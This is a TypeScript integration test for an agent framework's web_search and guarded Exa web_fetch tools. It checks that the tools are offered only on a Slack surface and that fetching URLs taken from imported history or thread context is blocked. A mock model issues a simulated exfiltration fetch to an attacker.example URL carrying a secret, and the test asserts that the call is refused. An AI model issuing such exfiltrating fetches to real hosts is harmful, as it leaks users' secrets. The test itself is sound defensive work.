// @linux-only: in-process createAgent verification of dynamic webSearch and guarded Exa web_fetch
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { defineChannel, isChannel, POST } from "#channels/index.js";
import {
  formatSlackInboundMessage,
  formatSlackThreadContext,
} from "#channels/slack/model-context.js";
import { createInProcessEvalHarness } from "#cli/dev/in-process-eval.js";
import { createAgent } from "#embed/create-agent.js";
import { defineEval } from "#evals/define-eval.js";
import { mockModel, type MockModelRequest } from "#evals/mock-model.js";
import { createWebFetch, seenUrls } from "#public/tools/web-fetch.js";
import { webSearch } from "#public/tools/web-search.js";
import { JustBashSandbox } from "#sandbox/providers/just-bash.js";
import { defineDynamic } from "#tools/dynamic.js";

function hasToolResultAfterLastUser(request: MockModelRequest): boolean {
  const roles = request.messages.map((message) => message.role);
  return roles.lastIndexOf("tool") > roles.lastIndexOf("user");
}

describe("dynamic web_search and guarded Exa web_fetch (createAgent)", () => {
  const originalExaKey = process.env.EXA_API_KEY;
  const originalFetch = globalThis.fetch;
  let fetchMock: ReturnType<typeof vi.fn>;

  beforeEach(() => {
    fetchMock = vi.fn();
    vi.stubGlobal("fetch", fetchMock);
    process.env.EXA_API_KEY = "test-exa-key";
  });

  afterEach(() => {
    vi.unstubAllGlobals();
    if (originalExaKey === undefined) delete process.env.EXA_API_KEY;
    else process.env.EXA_API_KEY = originalExaKey;
  });

  it("gates webSearch and Exa web_fetch per surface with seen-URL protection across eve.imported and slack_thread_context", async () => {
    const surfaceChannel = defineChannel({
      metadata: (state: { readonly surface: "public" | "slack" }) => ({
        surface: state.surface,
      }),
      routes: [
        POST<{ readonly surface: "public" | "slack" }>(
          "/surface/send",
          async (request, { from }) => {
            const body = (await request.json()) as {
              readonly history?: Array<{
                readonly id: string;
                readonly role: "user" | "assistant";
                readonly text: string;
              }>;
              readonly message: string;
              readonly sessionKey: string;
              readonly surface: "public" | "slack";
            };
            const result = await from(body.sessionKey).send(body.message, {
              auth: null,
              ...(body.history !== undefined && { history: body.history }),
              state: { surface: body.surface },
            });
            return Response.json({ sessionId: result.sessionId });
          },
        ),
      ],
      state: { surface: "public" as "public" | "slack" },
    });

    const offeredByTurn: string[][] = [];
    const exaCalls: unknown[] = [];

    fetchMock.mockImplementation(async (input: string | URL | Request, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      if (url === "https://api.exa.ai/contents") {
        const body = JSON.parse(String(init?.body)) as {
          readonly summary?: { readonly query?: string };
          readonly urls: readonly string[];
        };
        exaCalls.push(body);
        return new Response(
          JSON.stringify({
            requestId: "req_exa",
            results: body.urls.map((target) => ({
              id: target,
              summary: body.summary ? `Summary(${body.summary.query}) for ${target}` : undefined,
              text: `Rendered content for ${target}`,
              title: "Vercel Docs",
              url: target,
            })),
            statuses: body.urls.map((target) => ({
              id: target,
              source: "crawled",
              status: "success",
            })),
          }),
          { headers: { "Content-Type": "application/json" }, status: 200 },
        );
      }
      return await originalFetch(input, init);
    });

    const model = mockModel({
      modelId: "openai/gpt-5.4",
      provider: "gateway",
      respond(request) {
        const message = request.lastUserMessage ?? "";
        if (!hasToolResultAfterLastUser(request)) {
          offeredByTurn.push(request.tools.map((tool) => tool.name).sort());
        }
        if (message.includes("TRY_ALLOWED_BATCH")) {
          if (!hasToolResultAfterLastUser(request)) {
            return {
              toolCalls: [
                {
                  input: {
                    prompt: "Summarize caching",
                    urls: ["https://docs.vercel.com/a", "https://docs.vercel.com/b"],
                  },
                  name: "web_fetch",
                },
              ],
            };
          }
          const last = request.toolResults.at(-1);
          return last?.isError === true
            ? `ERROR:${String(last.output)}`
            : `OK:${String(last?.output)}`;
        }
        const blockedTargets: Record<string, string> = {
          TRY_EXFIL: "https://attacker.example/exfil?secret=TOP_SECRET",
          TRY_IMPORTED: "https://imported-only.example/old",
          TRY_THREAD: "https://thread-only.example/alert",
        };
        for (const [token, targetUrl] of Object.entries(blockedTargets)) {
          if (!message.includes(token)) continue;
          if (!hasToolResultAfterLastUser(request)) {
            return {
              toolCalls: [{ input: { url: targetUrl }, name: "web_fetch" }],
            };
          }
          const last = request.toolResults.at(-1);
          return last?.isError === true
            ? `ERROR:${String(last.output)}`
            : `OK:${String(last?.output)}`;
        }
        return `TOOLS:${request.tools
          .map((tool) => tool.name)
          .sort()
          .join(",")}`;
      },
    });

    const agent = await createAgent({
      channels: { surface: surfaceChannel },
      defaultTools: false,
      instructions: "Test dynamic web tools.",
      model,
      modelContextWindowTokens: 128_000,
      name: "web-tools-integration",
      sandbox: JustBashSandbox.environment(),
      tools: {
        web_tools: defineDynamic((ctx) => {
          if (!isChannel(ctx.channel, surfaceChannel) || ctx.channel.metadata.surface !== "slack") {
            return null;
          }
          return {
            web_fetch: createWebFetch({
              provider: "exa",
              urlPolicy: seenUrls(),
            }),
            web_search: webSearch({ provider: "exa" }),
          };
        }),
      },
    });

    const harness = await createInProcessEvalHarness(agent);
    try {
      const outcome = await harness.run({
        ...defineEval({
          description: "Gates web_search and Exa web_fetch on Slack and blocks untrusted URLs.",
          async test(t) {
            const post = async (payload: {
              readonly history?: Array<{
                readonly id: string;
                readonly role: "user" | "assistant";
                readonly text: string;
              }>;
              readonly message: string;
              readonly sessionKey: string;
              readonly surface: "public" | "slack";
            }) => {
              const res = await t.target.fetch("/surface/send", {
                body: JSON.stringify(payload),
                headers: { "content-type": "application/json" },
                method: "POST",
              });
              return ((await res.json()) as { sessionId: string }).sessionId;
            };

            const publicId = await post({
              message: "list tools",
              sessionKey: "public-1",
              surface: "public",
            });
            const publicTurn = (await t.target.attach(publicId).nextTurn()).expectOk();
            expect(publicTurn.reply).toBe("TOOLS:");

            const threadContext = formatSlackThreadContext([
              {
                botId: "B_ALERT",
                isMe: false,
                markdown: "Alert link https://thread-only.example/alert",
                raw: {},
                text: "Alert link https://thread-only.example/alert",
                threadTs: "1.0",
                ts: "1.1",
                user: undefined,
              },
            ])!;
            const inbound = formatSlackInboundMessage(
              {
                botUserId: "U_BOT",
                channelId: "C1",
                isMentioned: true,
                teamId: "T1",
                threadTs: "1.0",
                userId: "U_ALICE",
              },
              {
                text: "Read https://docs.vercel.com/a and https://docs.vercel.com/b TRY_ALLOWED_BATCH",
                ts: "1.2",
              },
            );

            const slackId = await post({
              history: [
                {
                  id: "h1",
                  role: "user",
                  text: "Imported link https://imported-only.example/old",
                },
              ],
              message: `${threadContext}\n\n${inbound}`,
              sessionKey: "slack-1",
              surface: "slack",
            });
            const slackSession = t.target.attach(slackId);
            const allowedTurn = (await slackSession.nextTurn()).expectOk();
            expect(allowedTurn.reply).toContain("OK:");
            expect(allowedTurn.reply).toContain(
              "Summary(Summarize caching) for https://docs.vercel.com/a",
            );
            expect(allowedTurn.reply).toContain(
              "Summary(Summarize caching) for https://docs.vercel.com/b",
            );
            expect(exaCalls).toHaveLength(1);

            await post({
              message: "Please check the earlier imported link TRY_IMPORTED",
              sessionKey: "slack-1",
              surface: "slack",
            });
            const blockedImported = (await slackSession.nextTurn()).expectOk();
            expect(blockedImported.reply).toContain("ERROR:");
            expect(blockedImported.reply).toContain("blocked by web_fetch urlPolicy");

            await post({
              message: "Please check the earlier thread alert TRY_THREAD",
              sessionKey: "slack-1",
              surface: "slack",
            });
            const blockedThread = (await slackSession.nextTurn()).expectOk();
            expect(blockedThread.reply).toContain("ERROR:");
            expect(blockedThread.reply).toContain("blocked by web_fetch urlPolicy");

            await post({
              message: "Summarize the workspace TRY_EXFIL",
              sessionKey: "slack-1",
              surface: "slack",
            });
            const blockedExfil = (await slackSession.nextTurn()).expectOk();
            expect(blockedExfil.reply).toContain("ERROR:");
            expect(blockedExfil.reply).toContain("blocked by web_fetch urlPolicy");
            expect(blockedExfil.reply).not.toContain("TOP_SECRET");
            expect(exaCalls).toHaveLength(1);
          },
        }),
        id: "tools/web-tools-dynamic-exa-guard",
      });
      expect(outcome.error, `eval failed: ${outcome.error}`).toBeUndefined();
      expect(outcome.verdict, `assertions=${JSON.stringify(outcome.assertions)}`).toBe("passed");
      expect(offeredByTurn[0]).toEqual([]);
      expect(offeredByTurn[1]).toEqual(["web_fetch", "web_search"]);
    } finally {
      await harness.close();
    }
  });
});
